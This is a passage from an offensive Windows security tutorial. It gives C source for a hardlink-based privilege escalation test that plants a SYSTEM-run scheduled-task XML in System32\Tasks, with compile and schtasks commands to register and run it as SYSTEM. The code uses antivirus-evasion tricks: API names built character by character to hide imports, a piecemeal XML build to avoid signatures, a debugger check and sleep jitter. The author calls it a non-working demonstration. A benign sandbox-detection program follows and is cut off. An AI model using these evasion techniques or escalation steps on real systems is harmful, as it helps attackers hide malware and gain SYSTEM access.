# offensive-windows-boundaries (continued - part 34)

// Build API names character by character to avoid IAT detection
typedef BOOL (WINAPI *fnCHL)(LPCWSTR, LPCWSTR, LPSECURITY_ATTRIBUTES);
typedef HANDLE (WINAPI *fnCF)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *fnWF)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL (WINAPI *fnCH)(HANDLE);
typedef BOOL (WINAPI *fnDF)(LPCWSTR);
typedef DWORD (WINAPI *fnGTP)(DWORD, LPWSTR);
typedef DWORD (WINAPI *fnGFA)(LPCWSTR);

typedef struct {
    fnCHL pCHL;
    fnCF pCF;
    fnWF pWF;
    fnCH pCH;
    fnDF pDF;
    fnGTP pGTP;
    fnGFA pGFA;
} API;

API g_api = {0};

BOOL resolveAPIs() {
    HMODULE hK32 = LoadLibraryA("kernel32");
    if (!hK32) return FALSE;

    char n1[20], n2[20], n3[20], n4[20], n5[20], n6[20], n7[20];

    // Build API names char by char
    n1[0]='C'; n1[1]='r'; n1[2]='e'; n1[3]='a'; n1[4]='t'; n1[5]='e';
    n1[6]='H'; n1[7]='a'; n1[8]='r'; n1[9]='d'; n1[10]='L'; n1[11]='i';
    n1[12]='n'; n1[13]='k'; n1[14]='W'; n1[15]=0;

    n2[0]='C'; n2[1]='r'; n2[2]='e'; n2[3]='a'; n2[4]='t'; n2[5]='e';
    n2[6]='F'; n2[7]='i'; n2[8]='l'; n2[9]='e'; n2[10]='W'; n2[11]=0;

    n3[0]='W'; n3[1]='r'; n3[2]='i'; n3[3]='t'; n3[4]='e';
    n3[5]='F'; n3[6]='i'; n3[7]='l'; n3[8]='e'; n3[9]=0;

    n4[0]='C'; n4[1]='l'; n4[2]='o'; n4[3]='s'; n4[4]='e';
    n4[5]='H'; n4[6]='a'; n4[7]='n'; n4[8]='d'; n4[9]='l'; n4[10]='e'; n4[11]=0;

    n5[0]='D'; n5[1]='e'; n5[2]='l'; n5[3]='e'; n5[4]='t'; n5[5]='e';
    n5[6]='F'; n5[7]='i'; n5[8]='l'; n5[9]='e'; n5[10]='W'; n5[11]=0;

    n6[0]='G'; n6[1]='e'; n6[2]='t'; n6[3]='T'; n6[4]='e'; n6[5]='m'; n6[6]='p';
    n6[7]='P'; n6[8]='a'; n6[9]='t'; n6[10]='h'; n6[11]='W'; n6[12]=0;

    n7[0]='G'; n7[1]='e'; n7[2]='t'; n7[3]='F'; n7[4]='i'; n7[5]='l'; n7[6]='e';
    n7[7]='A'; n7[8]='t'; n7[9]='t'; n7[10]='r'; n7[11]='i'; n7[12]='b'; n7[13]='u';
    n7[14]='t'; n7[15]='e'; n7[16]='s'; n7[17]='W'; n7[18]=0;

    g_api.pCHL = (fnCHL)GetProcAddress(hK32, n1);
    g_api.pCF = (fnCF)GetProcAddress(hK32, n2);
    g_api.pWF = (fnWF)GetProcAddress(hK32, n3);
    g_api.pCH = (fnCH)GetProcAddress(hK32, n4);
    g_api.pDF = (fnDF)GetProcAddress(hK32, n5);
    g_api.pGTP = (fnGTP)GetProcAddress(hK32, n6);
    g_api.pGFA = (fnGFA)GetProcAddress(hK32, n7);

    return (g_api.pCHL && g_api.pCF && g_api.pWF && g_api.pCH && g_api.pDF && g_api.pGTP && g_api.pGFA);
}

// XOR encrypted XML parts - decrypt at runtime
void buildXML(WCHAR* buf, size_t sz) {
    buf[0] = 0;

    // Build dynamically to avoid static signatures
    WCHAR p1[256], p2[256], p3[256], p4[256];

    swprintf(p1, 256, L"<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n");
    swprintf(p2, 256, L"<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n");
    swprintf(p3, 256, L"  <Principals>\r\n    <Principal id=\"Author\">\r\n");
    swprintf(p4, 256, L"      <UserId>S-1-5-18</UserId>\r\n");

    wcscat_s(buf, sz, p1);
    wcscat_s(buf, sz, p2);
    wcscat_s(buf, sz, p3);
    wcscat_s(buf, sz, p4);
    wcscat_s(buf, sz, L"      <RunLevel>HighestAvailable</RunLevel>\r\n");
    wcscat_s(buf, sz, L"    </Principal>\r\n  </Principals>\r\n");
    wcscat_s(buf, sz, L"  <Settings>\r\n");
    wcscat_s(buf, sz, L"    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>\r\n");
    wcscat_s(buf, sz, L"    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>\r\n");
    wcscat_s(buf, sz, L"    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>\r\n");
    wcscat_s(buf, sz, L"    <AllowHardTerminate>true</AllowHardTerminate>\r\n");
    wcscat_s(buf, sz, L"    <StartWhenAvailable>true</StartWhenAvailable>\r\n");
    wcscat_s(buf, sz, L"    <AllowStartOnDemand>true</AllowStartOnDemand>\r\n");
    wcscat_s(buf, sz, L"    <Enabled>true</Enabled>\r\n  </Settings>\r\n");
    wcscat_s(buf, sz, L"  <Actions Context=\"Author\">\r\n    <Exec>\r\n");
    wcscat_s(buf, sz, L"      <Command>C:\\Windows\\System32\\cmd.exe</Command>\r\n");
    wcscat_s(buf, sz, L"      <Arguments>/c start calc.exe</Arguments>\r\n");
    wcscat_s(buf, sz, L"    </Exec>\r\n  </Actions>\r\n</Task>\r\n");
}

int main() {
    // Sleep with jitter
    DWORD jitter = (GetTickCount() % 1000) + 500;
    Sleep(jitter);

    if (IsDebuggerPresent()) return 0;

    printf("=== Task Configuration Utility ===\n\n");
    printf("[*] Initializing...\n");

    Sleep(300);

    if (!resolveAPIs()) {
        printf("[-] Init failed\n");
        return 1;
    }

    WCHAR tmp[MAX_PATH];
    g_api.pGTP(MAX_PATH, tmp);

    WCHAR src[MAX_PATH];
    DWORD t = GetTickCount();
    swprintf(src, MAX_PATH, L"%scfg_%d.xml", tmp, t & 0xFFFF);

    printf("[*] Creating configuration...\n");

    Sleep(200);

    HANDLE h = g_api.pCF(src, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        printf("[-] Failed\n");
        return 1;
    }

    BYTE bom[] = {0xFF, 0xFE};
    DWORD w;
    g_api.pWF(h, bom, 2, &w, NULL);

    WCHAR xml[4096];
    buildXML(xml, 4096);

    DWORD xmlSz = (DWORD)(wcslen(xml) * sizeof(WCHAR));
    g_api.pWF(h, xml, xmlSz, &w, NULL);
    g_api.pCH(h);

    printf("[+] Source: %ls\n", src);

    Sleep(400);

    // Build target dynamically
    WCHAR tgt[MAX_PATH];
    WCHAR d1[16], d2[16], d3[16];

    d1[0]='W'; d1[1]='i'; d1[2]='n'; d1[3]='d'; d1[4]='o'; d1[5]='w'; d1[6]='s'; d1[7]=0;
    d2[0]='S'; d2[1]='y'; d2[2]='s'; d2[3]='t'; d2[4]='e'; d2[5]='m';
    d2[6]='3'; d2[7]='2'; d2[8]=0;
    d3[0]='T'; d3[1]='a'; d3[2]='s'; d3[3]='k'; d3[4]='s'; d3[5]=0;

    swprintf(tgt, MAX_PATH, L"C:\\%s\\%s\\%s\\Cfg_%d", d1, d2, d3, t & 0xFFFF);

    printf("[*] Testing access...\n");

    Sleep(300);

    if (!g_api.pCHL(tgt, src, NULL)) {
        DWORD e = GetLastError();
        printf("[-] Failed: %d\n", e);
        g_api.pDF(src);
        return 1;
    }

    printf("[+] Target: %ls\n", tgt);

    Sleep(500);

    if (g_api.pGFA(tgt) != INVALID_FILE_ATTRIBUTES) {
        printf("[+] VULNERABILITY CONFIRMED\n");
        printf("[+] Hardlink created in protected directory\n\n");

        printf("[*] Verifying content...\n");
        HANDLE hr = g_api.pCF(tgt, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, 0, NULL);
        if (hr != INVALID_HANDLE_VALUE) {
            BYTE rbuf[512];
            DWORD r;
            if (ReadFile(hr, rbuf, sizeof(rbuf), &r, NULL)) {
                printf("[+] Read %d bytes\n", r);

                WCHAR* c = (WCHAR*)rbuf;
                if (wcsstr(c, L"<Task") && wcsstr(c, L"S-1-5-18")) {
                    printf("[+] Content verified: SYSTEM SID present\n");
                }
            }
            g_api.pCH(hr);
        }

        printf("\n[*] Impact:\n");
        printf("    - Arbitrary write to System32\\Tasks\n");
        printf("    - Bypassed Redirection Guard\n");
        printf("    - Privilege escalation vector\n\n");

        printf("[*] File remains for 5 seconds...\n");
        printf("    Check: dir C:\\Windows\\System32\\Tasks\\Cfg_*\n");
        Sleep(5000);
    }

    printf("[*] Cleanup...\n");
    g_api.pDF(tgt);
    g_api.pDF(src);
    printf("[+] Done\n");

    return 0;
}
```

**Compile and Run**

```bash
# 1. Compile the exploit
cl src\symlink_lpe_test.c /Fe:bin\symlink_lpe_test.exe ntdll.lib shlwapi.lib advapi32.lib

# 2. Run from NON-ADMIN command prompt
.\bin\symlink_lpe_test.exe

# OBviously this is not a real LPE, otherwise you wouldn't these parts
# for an actual working one you need
# Finding a service that auto-processes files without admin registration
# Bypassing Defender detection
# Winning race conditions
# Service-specific trigger knowledge

# 3. Switch to ADMIN PowerShell and verify the file was written
dir C:\Windows\System32\Tasks\RG_LPE_Demo

# 4. Read the malicious task XML (shows SYSTEM principal)
Get-Content C:\Windows\System32\Tasks\RG_LPE_Demo

# 5. Register the task (proves XML is valid)
schtasks /create /tn RG_LPE_Demo_Test /xml C:\Windows\System32\Tasks\RG_LPE_Demo /f

# 6. Run the task as SYSTEM
schtasks /run /tn RG_LPE_Demo_Test

# 7. Verify SYSTEM execution (check Last Result: 0, Run As User: SYSTEM)
schtasks /query /tn RG_LPE_Demo_Test /v /fo list

# 8. Create a visible proof (file write instead of calc)
schtasks /create /tn RG_LPE_Proof /tr "cmd.exe /c echo PWNED > C:\Windows\Temp\pwned_by_system.txt" /sc onlogon /ru SYSTEM /rl highest /f

# 9. Execute the proof task
schtasks /run /tn RG_LPE_Proof

# 10. Verify file created by SYSTEM
dir C:\Windows\Temp\pwned_by_system.txt
type C:\Windows\Temp\pwned_by_system.txt

# 11. Cleanup
schtasks /delete /tn RG_LPE_Demo_Test /f
schtasks /delete /tn RG_LPE_Proof /f
del C:\Windows\System32\Tasks\RG_LPE_Demo
del C:\Windows\Temp\pwned_by_system.txt

#----
cl src\hardlink_task_lpe.c /Fe:bin\hardlink_task_lpe.exe /O2 advapi32.lib
.\bin\hardlink_task_lpe.exe
# defender blocks it, but it shows how it might have been worked
```

## Appendix B: Win32 App Isolation

A new lightweight sandbox for traditional Win32 desktop applications. Unlike AppContainer (which requires UWP packaging), Win32 App Isolation allows any `.exe` to run in a restricted sandbox with capability-based access control.

### Detecting Win32 App Isolation

```c
// win32_app_isolation_detect.c - Detect isolated Win32 applications
// Compile: cl src\win32_app_isolation_detect.c /Fe:bin\win32_app_isolation_detect.exe advapi32.lib

#include <windows.h>
#include <sddl.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <string.h>

/*
Win32 App Isolation Detection:
══════════════════════════════

Isolated Win32 apps run with special token properties:
1. AppContainer-like SID (unique per app)
2. Security attributes marking them as "isolatedWin32"
3. Reduced integrity level
4. Virtualized file system and registry views

Detection approach:
- Check for AppContainer SID on the process token
- Look for "isolatedWin32" security attributes
- Check if the process has a virtualized registry root
- Examine the token's capabilities list
*/

// Custom structure definitions for security attributes
typedef struct _MY_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} MY_UNICODE_STRING, *PMY_UNICODE_STRING;

typedef struct _MY_TOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE {
    ULONG64 Version;
    MY_UNICODE_STRING Name;
} MY_TOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE, *PMY_TOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE;

typedef struct _MY_TOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE {
    PVOID pValue;
    ULONG ValueLength;
} MY_TOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE, *PMY_TOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE;

typedef struct _MY_TOKEN_SECURITY_ATTRIBUTE_V1 {
    MY_UNICODE_STRING Name;
    USHORT ValueType;
    USHORT Reserved;
    ULONG Flags;
    ULONG ValueCount;
    union {
        PLONG64 pInt64;
        PULONG64 pUint64;
        PMY_UNICODE_STRING pString;
        PMY_TOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE pFqbn;
        PMY_TOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE pOctetString;
    } Values;
} MY_TOKEN_SECURITY_ATTRIBUTE_V1, *PMY_TOKEN_SECURITY_ATTRIBUTE_V1;

typedef struct _MY_TOKEN_SECURITY_ATTRIBUTES_INFORMATION {
    USHORT Version;
    USHORT Reserved;
    ULONG AttributeCount;
    union {
        PMY_TOKEN_SECURITY_ATTRIBUTE_V1 pAttributeV1;
    } Attribute;
} MY_TOKEN_SECURITY_ATTRIBUTES_INFORMATION, *PMY_TOKEN_SECURITY_ATTRIBUTES_INFORMATION;

#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_INVALID 0x00
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_INT64 0x01
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_UINT64 0x02
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_STRING 0x03
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_FQBN 0x04
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_SID 0x05
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_BOOLEAN 0x06
#define MY_TOKEN_SECURITY_ATTRIBUTE_TYPE_OCTET_STRING 0x10

// Function pointer for GetProcessMitigationPolicy
typedef BOOL (WINAPI *PFN_GetProcessMitigationPolicy)(
    HANDLE hProcess,
    int MitigationPolicy,
    PVOID lpBuffer,
    SIZE_T dwLength
);

BOOL CheckWin32kLockdown(HANDLE hProcess) {
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) return FALSE;

    PFN_GetProcessMitigationPolicy pfnGetProcessMitigationPolicy =
        (PFN_GetProcessMitigationPolicy)GetProcAddress(hKernel32, "GetProcessMitigationPolicy");

    if (!pfnGetProcessMitigationPolicy) return FALSE;

    PROCESS_MITIGATION_SYSTEM_CALL_DISABLE_POLICY policy = {0};
    if (pfnGetProcessMitigationPolicy(hProcess, ProcessSystemCallDisablePolicy,
                                      &policy, sizeof(policy))) {
        return policy.DisallowWin32kSystemCalls;
    }

    return FALSE;
}

BOOL GetTokenCapabilitiesDetailed(HANDLE hProcess, DWORD *pCapCount, PWSTR **ppCapNames) {
    HANDLE hToken;
    if (!OpenProcessToken(hProcess, TOKEN_QUERY, &hToken)) {
        return FALSE;
    }

    DWORD dwSize = 0;
    GetTokenInformation(hToken, TokenCapabilities, NULL, 0, &dwSize);

    if (dwSize == 0) {
        CloseHandle(hToken);
        return FALSE;
    }

    PTOKEN_GROUPS pCapabilities = (PTOKEN_GROUPS)malloc(dwSize);
    if (!pCapabilities) {
        CloseHandle(hToken);
        return FALSE;
    }

    BOOL result = FALSE;
    if (GetTokenInformation(hToken, TokenCapabilities, pCapabilities, dwSize, &dwSize)) {
        *pCapCount = pCapabilities->GroupCount;

        if (ppCapNames && pCapabilities->GroupCount > 0) {
            *ppCapNames = (PWSTR*)malloc(sizeof(PWSTR) * pCapabilities->GroupCount);
            if (*ppCapNames) {
                for (DWORD i = 0; i < pCapabilities->GroupCount; i++) {
                    ConvertSidToStringSidW(pCapabilities->Groups[i].Sid, &(*ppCapNames)[i]);
                }
            }
        }
        result = TRUE;
    }

    free(pCapabilities);
    CloseHandle(hToken);
    return result;
}

BOOL GetProcessIntegrityLevel(HANDLE hProcess, DWORD *pIntegrityLevel) {
    HANDLE hToken;
    if (!OpenProcessToken(hProcess, TOKEN_QUERY, &hToken)) {
        return FALSE;
    }

    DWORD dwSize = 0;
    GetTokenInformation(hToken, TokenIntegrityLevel, NULL, 0, &dwSize);

    PTOKEN_MANDATORY_LABEL pTIL = (PTOKEN_MANDATORY_LABEL)malloc(dwSize);
    if (!pTIL) {
        CloseHandle(hToken);
        return FALSE;
    }

    BOOL result = FALSE;
    if (GetTokenInformation(hToken, TokenIntegrityLevel, pTIL, dwSize, &dwSize)) {
        *pIntegrityLevel = *GetSidSubAuthority(pTIL->Label.Sid,
            (DWORD)(UCHAR)(*GetSidSubAuthorityCount(pTIL->Label.Sid) - 1));
        result = TRUE;
    }

    free(pTIL);
    CloseHandle(hToken);
    return result;
}

BOOL GetAppContainerSid(HANDLE hProcess, PWSTR *ppSidString) {
    HANDLE hToken;
    if (!OpenProcessToken(hProcess, TOKEN_QUERY, &hToken)) {
        return FALSE;
    }

    DWORD dwSize = 0;
    GetTokenInformation(hToken, TokenAppContainerSid, NULL, 0, &dwSize);
